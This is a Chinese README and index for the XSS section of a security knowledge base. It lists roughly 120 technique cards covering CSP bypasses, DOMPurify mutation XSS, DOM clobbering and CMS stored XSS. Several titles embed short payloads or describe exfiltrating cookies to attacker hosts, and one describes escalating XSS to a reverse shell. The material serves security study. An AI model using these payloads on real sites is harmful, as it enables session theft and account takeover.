# XSS

## 这层是什么

反射/存储/DOM XSS、绕过与利用。

## 允许放入

- 一个具体场景/技巧的蒸馏卡片（原理、触发条件、利用步骤、PoC、检测与防御）
- 该层技术的总览、术语、前置知识、目录导航
- 经过核对的攻防思路与最小复现片段

## 不允许放入

- CVE 详情与版本清单（统一放 cve/）
- 安全资讯、招聘、活动、纯新闻
- 未提炼的原文转载、长段摘录
- 与主题无关的工具安装教程

## 子目录

- （暂无子目录；新增场景卡直接放在本目录）

## 场景索引

<!-- AUTO-INDEX:START -->
| 卡片 | 状态 | 置信度 | 更新时间 |
|---|---|---|---|
| [.htaccess 注入 highlight.string / docref_root 配置造成 XSS](web-generic-xss-php-config-highlight-docref.md) | verified | high | 2026-11-05 |
| [<plaintext> 截断的反射 XSS 逃逸：前 1024 字节注入 <meta charset=cp1025> 切换页面编码，<plaintext> 字节被按 cp1025 重解码不再是标签，再送 cp1025 字节序列组成 <img onerror> 执行](web-generic-xss-plaintext-escape-meta-charset-cp1025-redecode.md) | verified | medium | 2026-12-22 |
| [<textarea> 内反射 + 服务端删 <script> + IE XSS 保护（X-XSS-Protection: 1）：payload <textarea><img src=1 on<script>error=alert(document.domain)> 被拼回 onerror= 在 IE 下执行](web-generic-xss-ie-xss-protection-textarea-script-strip-onerror-recombine.md) | verified | low | 2026-12-22 |
| [`<!--<script >` 触发 script data escaped/double-escaped 重解析：把 HTML 输出点变成 JS](web-generic-xss-script-tag-html-comment-double-escape.md) | verified | high | 2026-11-10 |
| [ACME http-01 验证路径回显 XSS：托管商把请求 URL 中的 KEY1 拼成 KEY1.KEY2 响应，/.well-known/acme-challenge/ 路径内容被反射执行](web-generic-xss-acme-http01-challenge-path-reflection.md) | verified | medium | 2026-12-20 |
| [AEM ?debug=layout 调试模式把 404 路径原样嵌进布局调试 HTML：缺 > 的未闭合 body 标签借响应后续 > 闭合、onpointerenter 与属性拼 alert 绕 WAF 的反射型 XSS](web-generic-xss-aem-debug-layout-url-reflection.md) | verified | medium | 2026-12-18 |
| [AI 对话页面输出型 XSS：提示词诱导模型输出 HTML，前端把 AI 回复当富文本渲染即执行](web-generic-xss-ai-chat-output-prompt-injection.md) | verified | high | 2026-11-06 |
| [Anchor CMS current_url 经 FILTER_SANITIZE_URL+parse_url 取 PATH 后回显 404 页：<> 未被过滤导致反射 XSS](web-generic-xss-anchor-cms-current-url-sanitize-path.md) | verified | high | 2026-12-13 |
| [AngularJS 1.4.x 沙箱逃逸武器化：charAt=[].join + $eval 突破沙箱，Cookie 外带（location/$.get/XHR）、Base64 eval(atob) 长载荷与 XHR 拉钓鱼页替换 body](web-generic-xss-angularjs-sandbox-escape-charat-eval-weaponization.md) | verified | high | 2026-12-16 |
| [AngularJS 1.6.1 ng-app ng-csp 无 unsafe-eval 绕过 CSP：ng-focus $event.view 得 window，[1].reduce(value.alert, ...) 原生调用 alert](web-generic-xss-csp-angularjs-ng-csp-ng-focus-reduce-bypass.md) | verified | medium | 2026-12-17 |
| [AngularJS ng-include src 表达式注入：包含同源反射页面并借其参数触发 XSS](web-generic-xss-angularjs-ng-include-src-expression.md) | verified | medium | 2026-11-14 |
| [AngularJS {{ }} 插值存储 XSS 提权：资料页用户名 {{alert(1)}} 绕过 HTML 转义，短 payload {{eval(atob(window.name))}} 借 window.name 带完整利用代码，管理员会话下抓 CSRF token 并 PUT 自己账户 csc=1 升管理员](web-generic-xss-angularjs-profile-name-interpolation-window-name-eval-self-privilege-escalation.md) | verified | high | 2026-12-15 |
| [AngularJS 表达式沙箱逃逸：constructor.constructor 与 charAt 覆写绕过](web-generic-xss-angularjs-sandbox-escape.md) | verified | high | 2026-11-05 |
| [application/json 反射点的 IE 处理：iframe 经 Location 跳转落到 JSON 端点后再 location.reload()，IE11 把 JSON 响应按 HTML 解析执行；修复为 X-Content-Type-Options: nosniff](web-generic-xss-ie-json-content-type-iframe-reload-sniff.md) | verified | low | 2026-12-22 |
| [ASP.NET 无 Cookie 会话标识符路径注入 XSS：ResolveUrl 把 (A(...))/(S(...)) 段拼进资源 URL 触发属性逃逸](web-generic-xss-aspnet-cookieless-session-id-resolveurl-path-injection.md) | verified | high | 2026-12-14 |
| [Azure DevOps Markdown 渲染未转义（CVE-2019-0742）：pull request 描述里 `$%<img src=1>$` 让 HTML 标签穿透渲染成存储型 XSS](web-generic-xss-azure-devops-markdown-dollar-percent-html-injection.md) | verified | high | 2026-12-17 |
| [BageCMS 3.1.0 后台站点设置的管理员邮箱无过滤，前台 footer.php 原样 echo 形成全站存储型 XSS](web-generic-xss-bagecms-site-setting-admin-email-footer-stored.md) | verified | high | 2026-11-17 |
| [BeautifulSoup find_all 标签检测绕过：畸形/未闭合标签在浏览器仍执行的解析器差异](web-generic-xss-beautifulsoup-findall-parser-differential-bypass.md) | verified | high | 2026-11-08 |
| [BlueCMS 会员发布新闻 content 只过 filter_data 标签黑名单：img/svg/a/button 绕过写入文章表，管理员编辑时触发存储型 XSS](web-generic-xss-bluecms-news-content-filter-data-blacklist-bypass.md) | verified | high | 2026-11-15 |
| [BlueCMS 留言板 page_id 未编码输出到 hidden input：addslashes 加的反斜杠在 HTML 中无效，引号仍可闭合属性触发反射型 XSS](web-generic-xss-bluecms-guestbook-pageid-attribute-breakout.md) | verified | high | 2026-11-15 |
| [Bootstrap popover 属性注入 DOM XSS：data-container/data-content 将载荷送入 jQuery html() 与 eval sink](web-generic-xss-bootstrap-popover-data-content-eval-dom.md) | verified | medium | 2026-11-14 |
| [Cache Storage 缓存投毒持久 XSS：caches.open + cache.put 覆盖 SW/Workbox 优先读取的静态 JS 缓存条目，响应体拼 replay 源码并 setInterval 500ms 反复覆盖防刷回，每次页面加载执行投毒脚本](web-generic-xss-cache-storage-cache-put-overwrite-sw-static-js-persist.md) | verified | medium | 2026-12-20 |
| [Cacti 1.1.27 CVE-2017-16785：pathinfo 模式下 URL 路径中的单引号经 PHP_SELF 进入 auth_login.php 的 form action（未登录）及 REQUEST_URI 进入 global_session.php 的 JS requestURI（登录前后）→ 反射型 XSS](web-generic-xss-cacti-cve-2017-16785-pathinfo-php-self-quote-login-form-request-uri.md) | verified | high | 2026-12-22 |
| [canonical link 标签注入 accesskey+onclick：快捷键激活 <link> 触发反射型 XSS](web-generic-xss-canonical-link-accesskey-onclick.md) | verified | high | 2026-11-14 |
| [Catfish CMS (鲇鱼CMS) catfishajax/index 的 return 参数未过滤直接 echo，仅用 substr(referer) 比对 Host 作限制：伪造 Referer 即反射型 XSS](web-generic-xss-catfish-catfishajax-return-referer-check-reflected.md) | verified | high | 2026-12-15 |
| [Catfish CMS 评论存储型 XSS：filterJs 的 while 门控只查 script/style/iframe/frame/onclick 五关键字且事件正则强制引号，无引号 onerror 或未被门控的 onmouseover 绕过](web-generic-xss-catfish-comment-filterjs-while-gate-unquoted-handler-stored.md) | verified | high | 2026-12-21 |
| [ChatterMate <=1.0.8 存储型 XSS：widget 聊天消息未过滤落库，后台会话查看触发 iframe javascript URI 窃取管理员凭据（CVE-2026-24399）](web-generic-xss-chattermate-widget-message-stored-xss.md) | verified | high | 2026-11-06 |
| [Chrome XSS Auditor 不扫描 XML：用 <?xml?> 声明 + xmlns:x 绑定 XHTML 命名空间的 <x:script> 让 XML 响应直接执行脚本](web-generic-xss-chrome-xss-auditor-xml-xhtml-namespace-script.md) | verified | medium | 2026-12-20 |
| [Chrome XSS Auditor 反射比对绕过：输出端实体编码使响应 token 与 URL 不一致，反射型 payload 免于拦截](web-generic-xss-chrome-xss-auditor-reflection-mismatch-bypass.md) | verified | high | 2026-11-15 |
| [Chrome XSS Auditor 绕过：反射 XSS 中 script src 故意写 http:// 经 Cloudflare CDN 自动升级为 https:// 并补引号，URL 与响应失配放行](web-generic-xss-chrome-xss-auditor-cdn-http-https-upgrade-mismatch.md) | verified | high | 2026-12-16 |
| [Chrome 扩展 _getBundleUrl 资源路径拼接缺陷致 Universal XSS：postMessage 触发 installAndSerializeAll 向所有 frame 注入任意外部脚本](web-generic-xss-chrome-extension-getbundleurl-resource-path-concat-universal-xss.md) | verified | high | 2026-12-15 |
| [Chrome 扩展 popup 未转义拼接网页可控链接数据致 DOM XSS：CSP 白名单 googleapis 引 AngularJS/Prototype 绕过 + web_accessible_resources 通配 iframe popup 免交互升级 UXSS](web-generic-xss-chrome-extension-popup-dom-injection-csp-bypass-uxss.md) | verified | medium | 2026-12-17 |
| [Chromium 内核浏览器 Flash 消息循环 UXSS（CVE-2016-1631）：PPB_Flash_MessageLoop 嵌套消息循环未推迟页面加载，跨源文档在脚本回调期间加载后以 javascript: 伪协议在目标源执行脚本](web-generic-xss-chromium-flash-message-loop-uxss-cve-2016-1631.md) | verified | high | 2026-12-22 |
| [Chromium 内核浏览器全局函数声明提升覆盖原生只读 window.location：document.location 备份原对象，__defineSetter__/Proxy 钩住 href 赋值把 location.href 跳转改向攻击者站点](web-generic-xss-global-function-declaration-hoist-location-hijack.md) | verified | medium | 2026-12-22 |
| [Chromium 内核浏览器全局函数声明提升覆盖原生只读 window.navigator：隐藏 iframe 取回未被覆盖的原生 Navigator，Proxy 拦截 get 返回伪造 userAgent](web-generic-xss-global-function-declaration-hoist-navigator-ua-spoof.md) | verified | medium | 2026-12-22 |
| [Closure HTML Sanitizer 属性白名单用 in 查通配符键：污染 Object.prototype['* ONERROR'] 放行所有标签事件属性](web-generic-xss-closure-sanitizer-attribute-whitelist-prototype-pollution.md) | verified | medium | 2026-11-21 |
| [CodeIgniter xss_clean 消毒盲点：onclick 等事件处理器不在关键字表，括号实体化后 HTML 解码仍执行，引号闭合即可注入存储型 XSS](web-generic-xss-codeigniter-xss-clean-event-handler-entity-bypass.md) | verified | high | 2026-12-14 |
| [Content-Encoding: deflate 让浏览器自动解压绕过 HTML 实体编码：ascii-zip 生成纯 [A-Za-z0-9] 压缩串，被控响应头改 text/html 后解出 <script> XSS](web-generic-xss-content-encoding-deflate-ascii-zip-html-entity-bypass.md) | verified | high | 2026-12-16 |
| [Cookie 型 Self-XSS 放大：用同父域子域的反射 XSS 写 domain Cookie（domain=.example.com）再跳转主域页面，把只能打自己的 Self-XSS 变成打任意访客的 XSS](web-generic-xss-cookie-self-xss-subdomain-domain-cookie-escalation.md) | verified | high | 2026-12-17 |
| [Cookie 型 XSS 升级为反射型：借 URL 参数把 payload 写进 cookie，再不带参数访问让页面从 cookie 取 payload 拼进 JS 执行](web-generic-xss-cookie-reflected-redirect-param-two-request.md) | verified | high | 2026-12-14 |
| [CookieShop 商品搜索 keyword 反射型 XSS：JSP 直接输出 ${param.keyword}](cookieshop-goods-search-keyword-reflected-xss.md) | verified | high | 2026-11-08 |
| [CookieShop 注册资料存储型 XSS：邮箱/描述/地址未过滤，后台用户与订单列表直接渲染](cookieshop-user-profile-stored-xss-admin-list.md) | verified | high | 2026-11-08 |
| [CSP 'self' 与域名尾点（FQDN trailing dot）拆分：用 host. 访问页面使 origin 主机串与裸域脚本 URL 不匹配，'self' 放行的保护性 sandbox.js 被 CSP 拦截不加载，显式白名单源与内联脚本照常执行](web-generic-xss-csp-self-trailing-dot-hostname-fqdn-sandbox-script-block.md) | verified | high | 2026-12-15 |
| [CSP 'unsafe-eval' 下分段取得 eval 并执行 iframe name 外置载荷：单段 6 字符绕过长度限制](web-generic-xss-csp-unsafe-eval-name-externalized-staged-eval.md) | verified | high | 2026-11-15 |
| [CSP allowlist 放行 *.google.com 的绕过：借 accounts.google.com OAuth revoke 接口的 callback 参数反射执行任意 JS](web-generic-xss-csp-allowlist-google-oauth-revoke-jsonp-callback.md) | verified | medium | 2026-11-17 |
| [CSP allowlist 绕过：白名单域旧版 jQuery 与 youtube.js DOM XSS gadget，配合 unsafe-eval 脚本转换执行](web-generic-xss-csp-allowlist-paypalobjects-jquery-youtube-gadget.md) | verified | high | 2026-11-17 |
| [CSP default-src 'self' 下同源 JSONP 回调执行任意 JS：反射点转义引号/反斜杠时改用 iframe srcdoc 无引号属性 + 全数值 HTML 实体编码，并用 。→\u3002 失配绕过 Chrome XSS Auditor](web-generic-xss-csp-self-jsonp-srcdoc-html-entity-quote-backslash-escape.md) | verified | high | 2026-12-16 |
| [CSP default-src 'self' 下同源回调脚本多段分片：单段 7 字符限制时用多个 script 标签拼出 a=alert 与 a(13)](web-generic-xss-csp-self-callback-perload-char-limit-staging.md) | verified | high | 2026-11-15 |
| [CSP default-src 'self' 绕过：iframe 加载同源无 CSP 头的静态资源（robots.txt/favicon/css/js/图片），浏览器将其渲染为 HTML 文档后注入外链 script](web-generic-xss-csp-self-iframe-static-resource-no-csp-script-inject.md) | verified | high | 2026-12-21 |
| [CSP default-src 'self' 绕过：同源错误页回显路径作外链 JS（闭合引号），iframe srcdoc 让注入的 script 执行](web-generic-xss-csp-self-error-page-script-src-srcdoc.md) | verified | medium | 2026-12-13 |
| [CSP frame-src 通配子域白名单 + 兄弟子域反射 XSS：iframe 子页 document.domain 设为父域同源后 window.open 带出 parent.document.cookie](web-generic-xss-csp-frame-src-wildcard-subdomain-document-domain-parent-cookie.md) | verified | medium | 2026-12-18 |
| [CSP nonce 对纯静态 DOM XSS 无效：location.hash 不触发后端响应、nonce 不刷新，注入脚本仍可带合法 nonce；无脚本时用 CSS 属性选择器按前缀把属性（nonce 等）逐字符外带](web-generic-xss-csp-nonce-static-dom-xss-hash-css-attribute-exfil.md) | verified | medium | 2026-12-22 |
| [CSP nonce 窃取：注入不完整 <script 标签把后续合法脚本的 nonce 变成自己的属性（Chrome 用同名属性规避解析报错）](web-generic-xss-csp-nonce-incomplete-script-duplicate-attr.md) | verified | high | 2026-11-14 |
| [CSP nonce 静态复用绕过：服务启动时只生成一次的 nonce 可被预先读取，注入带同一 nonce 的内联 script 即可在 script-src nonce-xxx 策略下执行任意 JS](web-generic-xss-csp-static-nonce-reuse-injected-script.md) | verified | high | 2026-11-17 |
| [CSP nonce 页面未限制 base-uri：<base> 改写相对路径 script 的加载源，借用页面 nonce 执行攻击者 JS](web-generic-xss-csp-nonce-base-uri-relative-script.md) | verified | medium | 2026-11-14 |
| [CSP sandbox allow-scripts allow-same-origin + Object.freeze(document.location) 下的 XSS 外带：改 location.hostname 仍可触发导航，把 cookie 十六进制拼进子域名看 DNS 查询记录（ceye.io）](web-generic-xss-csp-sandbox-frozen-location-hostname-dns-exfil.md) | verified | high | 2026-12-16 |
| [CSP script-src 'self' 下用 <embed type="application/x-shockwave-flash"> 把仅允许 .jpg 上传的 SWF 载荷按 Flash 加载：Firefox 无视服务器 MIME 以 type 属性为准，同源执行 ActionScript 绕过 CSP](web-generic-xss-csp-self-embed-type-flash-jpg-mime-override.md) | verified | medium | 2026-12-22 |
| [CSP script-src 'self' 下通过同源 JSONP 回调注入执行任意 JS](web-generic-xss-csp-self-jsonp-callback-bypass.md) | verified | high | 2026-11-05 |
| [CSP script-src 'self' 绕过：上传任意 JS 为头像，note 注入 <script src=/static/img/uploads/N> 同源执行](web-generic-xss-csp-self-uploaded-js-same-origin-script.md) | verified | high | 2026-11-08 |
| [CSP script-src 含 unsafe-inline 时内联脚本照常执行：白名单只拦外链 script src，注入的 <script> 直接弹 document.cookie](web-generic-xss-csp-unsafe-inline-inline-script-xss.md) | verified | high | 2026-12-22 |
| [CSP script-src 白名单放行 ajax.googleapis.com 且无 unsafe-eval：ng-app ng-csp + AngularJS 1.0.1 + Prototype 1.7.2.0 的 $on.curry 表达式逃逸绕过](web-generic-xss-csp-allowlist-googleapis-angularjs-ng-csp-prototype-curry.md) | verified | medium | 2026-12-17 |
| [CSP script-src 目录级白名单被同目录开放重定向绕过：借 static/302.php?url= 跳到上传的 JS 文件执行，绕开仅允许 /static/ 的脚本源限制](web-generic-xss-csp-directory-allowlist-open-redirect-302-script-bypass.md) | verified | medium | 2026-12-22 |
| [CSP script-src 通配子域白名单绕过：十六进制 IP 编码子域指向攻击者服务器，从白名单域加载 JS 打存储型 XSS 外带管理员 Cookie](web-generic-xss-csp-wildcard-subdomain-hex-ip-host-bypass.md) | verified | medium | 2026-12-19 |
| [CSP 下用 dns-prefetch 把 Cookie 编码进子域经 DNS 外带：不触发 connect-src/img-src 的预解析通道](web-generic-xss-dns-prefetch-csp-cookie-dns-exfil.md) | verified | medium | 2026-12-14 |
| [CSP 写了 default-src 'self' 仍可绕：script-src 'unsafe-inline' 下内联脚本动态插入 <link rel="prefetch" href="//attacker/?+document.cookie">，Chrome 下 prefetch 预加载请求不受 default-src/connect-src 约束把 Cookie 带出](web-generic-xss-csp-default-src-self-link-prefetch-cookie-exfil-chrome.md) | verified | medium | 2026-12-22 |
| [CSP 只保护声明策略的文档：同源无 CSP 页面存在 XSS 时，用 iframe 嵌入受 CSP 保护页面并读取其 DOM 绕过](web-generic-xss-csp-same-origin-iframe-no-csp-dom-read.md) | verified | high | 2026-12-16 |
| [CSP 只限制资源加载不限制顶层导航：内联脚本可执行但外带通道被挡时用 location.href/window.open 拼数据跳转外带，无脚本时 meta refresh 直接导航](web-generic-xss-csp-navigation-location-meta-refresh-exfil.md) | verified | high | 2026-12-14 |
| [CSP 含 unsafe-eval 或 strict-dynamic 时用 jQuery Mobile 的 data-role=popup id 属性吞入 script 绕过 CSP](web-generic-xss-csp-unsafe-eval-jquery-mobile-popup-id-gadget.md) | verified | low | 2026-12-16 |
| [CSP 白名单 CDN + unsafe-eval 加载低版本 AngularJS 1.0.8：ng-app 花括号模板注入 constructor.constructor 执行任意 JS 绕过 CSP](web-generic-xss-csp-allowlist-cdn-angularjs-template-injection.md) | verified | medium | 2026-12-16 |
| [CSP 白名单包含可被劫持子域：接管子域后在白名单源托管恶意 JS，绕过 CSP 在目标页执行任意脚本](web-generic-xss-csp-whitelist-hijacked-subdomain-script.md) | verified | medium | 2026-12-20 |
| [CSP 白名单放行 google-analytics.com 且含 unsafe-eval：用 Google Tag Manager 自定义 JavaScript 变量托管任意 JS，经 gtm/js 外链加载执行](web-generic-xss-csp-allowlist-google-analytics-gtm-custom-js.md) | verified | high | 2026-12-16 |
| [CSP 白名单绕过：内联被 nonce 封死、直接插入的 script src 走 domManip/eval 被 unsafe-eval 拦——改在 iframe srcdoc 里放 `<script src>` 指向白名单域上的仓库 JS 文件](web-generic-xss-csp-allowlist-srcdoc-script-src-whitelisted-repo-file.md) | verified | high | 2026-12-17 |
| [CSP 缺 default-src 时用 <link rel=prefetch> 外带 Cookie：在 script-src 含 unsafe-inline 下 javascript: 伪协议执行内联脚本，动态插入 rel=prefetch 指向 //attacker/?${document.cookie} 发出预加载请求](web-generic-xss-csp-missing-default-src-link-prefetch-cookie-exfil.md) | verified | medium | 2026-12-18 |
| [CSP 通配子域白名单下的 JSONP 绕过：枚举 *.example.com 子域找到第三方 SaaS 托管子域 forms.example.com 的 getKnownLead?callback= 端点，用 external script 绕过“有 nonce 时 unsafe-inline 被忽略”的策略](web-generic-xss-csp-wildcard-subdomain-thirdparty-saas-jsonp.md) | verified | high | 2026-12-20 |
| [CSP 通配白名单 *.twimg.com JSONP callback 前缀校验绕过：callback=__twttr/fn 借 `/` 除法运算符求值右侧函数调用，window.__twttr 由元素 id 命名访问提供](web-generic-xss-csp-allowlist-twimg-jsonp-callback-slash-prefix-bypass.md) | verified | high | 2026-12-16 |
| [CSRF token 校验失败回显反射型 XSS 打 admin bot：token 原样进 text/html 的 JSON 错误串，img onerror eval(fromCharCode) 载外链 JS 同源取 token 调后台 API](web-generic-xss-csrf-token-error-reflection-admin-bot-same-origin-token-extract.md) | verified | medium | 2026-12-19 |
| [CSS 动画与 :target 过渡驱动的无交互 XSS：onanimationstart 与 ontransitionend/ontransitioncancel 自动触发](web-generic-xss-css-animation-transition-auto-trigger.md) | verified | medium | 2026-12-14 |
| [CSZ CMS 1.2.7 私信触发 email_logs 记录未过滤 User-Agent，后台首页原样 echo 致管理员存储型 XSS](web-generic-xss-cszcms-email-logs-user-agent-stored.md) | verified | high | 2026-12-13 |
| [CVE-2019-9168 WooCommerce PhotoSwipe 图片标题/caption 未转义存储型 XSS：附件 post_title/post_excerpt 进入 data-caption，产品页放大图片时在 caption 中执行](web-generic-xss-woocommerce-cve-2019-9168-photoswipe-data-caption-stored.md) | verified | high | 2026-12-17 |
| [CVE-2020-4046 WordPress 核心存储型 XSS：oEmbed iframe title 正则过滤被引号拼接绕过，投稿者帖子在管理员预览时注入 onload 并改插件 getshell](web-generic-xss-wordpress-oembed-iframe-title-attribute-breakout.md) | verified | high | 2026-11-22 |
| [CVE-2020-4054：Ruby Sanitize(RELAXED) 借 svg 外来内容解码实体 + style 文本不转义 + CSS 注释藏标签，净化后输出触发 XSS](web-generic-xss-ruby-sanitize-svg-style-foreign-content-css-comment-bypass.md) | verified | high | 2026-11-21 |
| [CVE-2024-4367 PDF.js FontMatrix 任意 JavaScript：恶意字体对象 + pypdf 注入正常 PDF](web-generic-xss-cve-2024-4367-pdfjs-fontmatrix-js.md) | verified | high | 2026-11-08 |
| [CyberChef 图表 color 参数 SVG 注入 XSS——Scatter/Series chart 未转义颜色属性，配方链接即可执行脚本](web-generic-xss-cyberchef-chart-color-svg-injection.md) | verified | high | 2026-11-16 |
| [data: iframe 配合无源校验的 postMessage 接收端导致父页面 DOM XSS](web-generic-xss-data-iframe-postmessage-innerhtml.md) | verified | high | 2026-11-05 |
| [DedeCMS V5.7.91 UTF8 后台 story_books.php keyword 反射型 XSS：搜索参数未转义回显，构造引号闭合注入脚本](web-generic-xss-dedecms-story-books-keyword-admin-reflected.md) | verified | low | 2026-11-14 |
| [Dify ECharts 代码块 new Function 存储型 XSS：聊天日志触发并邀请自己加入工作区（成员）](web-generic-xss-dify-echarts-new-function-workspace-takeover.md) | verified | high | 2026-11-06 |
| [DNS 记录值 XSS：把 <script> 载荷写进自己域名的 CNAME/MX 记录值，第三方 DNS 查询网站未转义渲染查询结果，就在查询站域名下执行脚本](web-generic-xss-dns-record-value-unescaped-lookup-site.md) | verified | medium | 2026-12-22 |
| [document.domain 父域放松 + 子域 XSS：参与页面都赋值同一上级域后互为同源，任一子域 XSS 可直接读写根域与兄弟子域（端口归一 null；Chromium 115+ 已移除 setter）](web-generic-xss-document-domain-relaxation-subdomain-xss-escalation.md) | verified | medium | 2026-12-17 |
| [document.write 拼接 script src 的 URL 参数注入：两参数分别控制路径与查询，加载同站 callback 回显端点执行任意 JS（xsstest5）](web-generic-xss-document-write-script-src-param-jsonp.md) | verified | high | 2026-11-15 |
| [document.write 注释包裹型 XSS：JS 字符串双引号被转义时从 HTML 注释层闭合，注入 javascript 伪协议链接执行](web-generic-xss-document-write-html-comment-breakout-javascript-href.md) | verified | high | 2026-11-14 |
| [DOM Clobbering iframe srcdoc 深层引用免 setTimeout：style @import 外部样式表延迟让 iframe 先渲染](web-generic-xss-dom-clobbering-iframe-srcdoc-import-delay-no-timeout.md) | verified | medium | 2026-12-14 |
| [DOM Clobbering 伪造浏览器扩展的 browser.extension.inIncognitoContext 检查：让扩展误判隐身模式并执行特权分支外带 flag](web-generic-xss-dom-clobbering-browser-extension-incognito-check.md) | verified | medium | 2026-12-10 |
| [DOM Clobbering 劫持 frame-buster 的 self.location：注入 <form ... name=self location='javascript:alert(...)'> 让 location=self.location 赋值成 javascript: URI 执行（IE8 文档模式）](web-generic-xss-dom-clobbering-self-location-frame-buster-ie8.md) | verified | medium | 2026-12-22 |
| [DOM Clobbering 劫持 window 配置变量 + DOMPurify 放行 form 导致 bot cookie 外带](web-generic-xss-dom-clobbering-window-globals-config-exfil.md) | verified | high | 2026-11-06 |
| [DOM Clobbering 劫持第三方库配置对象：HTMLCollection 静默赋值失效 + 库内 gadget 删 escapeHtml 后注入 iframe onload](web-generic-xss-dom-clobbering-library-config-gadget.md) | verified | medium | 2026-11-07 |
| [DOM Clobbering 同名 id 构造 HTMLCollection 篡改 a.b 引用：锚 href 经 cid: 保留双引号注入 innerHTML 触发 XSS](web-generic-xss-dom-clobbering-htmlcollection-anchor-cid-quote-injection.md) | verified | high | 2026-12-14 |
| [DOM Clobbering 用 iframe name+srcdoc 嵌套构造三层以上深层全局引用（a.b.c / a.b.c.d）](web-generic-xss-dom-clobbering-iframe-srcdoc-nested-deep-reference.md) | verified | medium | 2026-12-14 |
| [DOM Clobbering 用锚 href 的 URL 凭据构造 x.username/x.password 可控值](web-generic-xss-dom-clobbering-anchor-url-credentials-username-password.md) | verified | medium | 2026-12-14 |
| [DOM Clobbering 表单集合构造三层引用 x.y.z：HTMLCollection+name+控件 id 与 RadioNodeList forEach](web-generic-xss-dom-clobbering-form-collection-three-level-radionodelist.md) | verified | high | 2026-12-14 |
| [DOM Clobbering 覆盖 document.getElementById：让 if 判断抛错走 else 分支执行注入代码](web-generic-xss-dom-clobbering-document-getelementbyid-bypass.md) | verified | high | 2026-11-15 |
| [DOM Clobbering 覆盖 element.attributes 让属性黑名单清洗器跳过 form：onclick 留存触发 XSS](web-generic-xss-dom-clobbering-element-attributes-sanitizer-bypass.md) | verified | high | 2026-12-14 |
| [DOM Clobbering 覆盖 html-janitor 的 _sanitized 标志位：form 内 object name=_sanitized 让清理器跳过整棵子树](web-generic-xss-dom-clobbering-html-janitor-sanitized-flag-bypass.md) | verified | high | 2026-12-14 |
| [DOM Clobbering 锚 href 用 HTML 实体 &quot; 走私双引号注入 innerHTML 的 img src（URL 编码 %22 无效）](web-generic-xss-dom-clobbering-anchor-html-entity-quote-innerhtml.md) | verified | high | 2026-12-14 |
| [DOM Clobbering 锚值 URL 编码绕过：非特殊协议与 base 标签让 href 字符串化保留 <> 等字符](web-generic-xss-dom-clobbering-anchor-url-encoding-bypass-non-special-scheme-base.md) | verified | medium | 2026-12-14 |
| [DOM Clobbering：用 id/name 元素覆盖未声明的全局变量](web-generic-xss-dom-clobbering-window-name-collision.md) | verified | high | 2026-11-05 |
| [DOM XSS 借同源错误页差异注入 innerHTML：404 编码 vs 403 原样回显，配 ../ 穿越与参数二次编码](web-generic-xss-hash-xhr-innerhtml-error-page-differential-traversal.md) | verified | medium | 2026-12-13 |
| [DOM XSS 升级 RCE：XSS 作跳板加载 CVE-2018-8174（IE VBScript 引擎 UAF）公开 EXP 生成的 exploit.html，受害者 IE 被利用后反弹 shell](web-generic-xss-dom-xss-cve-2018-8174-browser-exploit-rce-reverse-shell.md) | verified | medium | 2026-12-18 |
| [DOM XSS 源到汇基础：location.hash 直入 innerHTML / document.write / eval 的三种 payload（#<svg/onload>、<script>、单引号闭合）](web-generic-xss-hash-source-innerhtml-documentwrite-eval-sinks.md) | verified | high | 2026-12-16 |
| [DOM XSS 的 URL fragment 白名单绕过：服务端只收到](web-generic-xss-url-fragment-whitelist-server-client-differential.md) | verified | medium | 2026-12-15 |
| [DOM XSS：getParam 从 location.search 取 platform 参数原样返回，eval(platform) 直接执行，?platform=alert(1) 即触发](web-generic-xss-dom-eval-getparam-location-search-param.md) | verified | high | 2026-12-18 |
| [DOM XSS：查询参数流入 location.href/form.action 未校验 scheme 导致 javascript: 伪协议执行](web-generic-xss-dom-js-scheme-navigation-sink.md) | verified | high | 2026-11-14 |
| [DOM-XSS 无回显时的构造：观察法、JS 断点与故意语法错误三路调试定位字符串拼接 sink](web-generic-xss-dom-hash-settimeout-debug-construction.md) | verified | high | 2026-11-09 |
| [DOMPurify 2.0.0 `<svg></p>` 突变 mXSS：SVG style 里 `</style><img onerror>` 藏在 id 属性中，重解析后落入 HTML 命名空间执行](web-generic-xss-dompurify-svg-p-style-mutation-mxss.md) | verified | high | 2026-12-14 |
| [DOMPurify 3.1.0 mXSS 绕过：506 层扁平化 + caption 突变把 onerror 弹入 HTML 命名空间](web-generic-xss-dompurify-mxss-caption-flattening.md) | verified | high | 2026-11-05 |
| [DOMPurify 3.1.1 深度限制绕过：form 命名属性劫持 parentNode 重新计数触发 mXSS](web-generic-xss-dompurify-parentnode-clobbering-depth-bypass.md) | verified | high | 2026-11-05 |
| [DOMPurify 3.2.x 全禁属性配置下的 MathML/style 解析混淆 mXSS：净化后重组再解析复活 img onerror](web-generic-xss-dompurify-mathml-style-parser-confusion-mxss.md) | verified | medium | 2026-12-10 |
| [DOMPurify < 2.0.17 命名空间混淆 mXSS：嵌套 form 重解析消失 + mglyph/malignmark 在 MathML 文本集成点下切到 MathML 命名空间，使 style 文本变成可解析节点逃出 img onerror](web-generic-xss-dompurify-mathml-mglyph-namespace-confusion-mxss.md) | verified | high | 2026-11-20 |
| [DOMPurify mXSS 检测正则 /<[/\w]/ 漏掉 `<{`：style 原始文本保留 `<`，服务端占位符替换后拼出 img 事件标签](web-generic-xss-dompurify-mxss-lt-brace-style-placeholder-splice.md) | verified | high | 2026-12-10 |
| [DOMPurify 净化后 textContent 再写 innerHTML：用 i 标签拆分重组出可执行标签](web-generic-xss-dompurify-textcontent-innerhtml-reparse.md) | verified | high | 2026-11-07 |
| [DOMPurify 分开净化后经服务端 {{content}} 占位符拼进属性：布局/内容两段各自安全、拼接后属性逃逸 XSS](web-generic-xss-dompurify-placeholder-splice-attribute-injection.md) | verified | high | 2026-12-10 |
| [DOMPurify 配置读取用 in 运算符：污染 Object.prototype.ALLOWED_ATTR 给 img 放行 onerror](web-generic-xss-dompurify-allowed-attr-in-operator-prototype-pollution.md) | verified | medium | 2026-11-21 |
| [DOMPurify 默认配置 + jQuery html() 二次解析 mXSS：option 触发 wrapMap 补包 select 重解析，style rawtext 里的 img onerror 被拼接进 DOM 执行](web-generic-xss-dompurify-jquery-html-option-wrapmap-reparse.md) | verified | medium | 2026-12-16 |
| [Draft List 短代码先 kses 过滤后替换占位符，草稿标题逃逸属性触发存储型 XSS](web-generic-xss-wordpress-draftlist-kses-before-placeholder.md) | verified | high | 2026-11-05 |
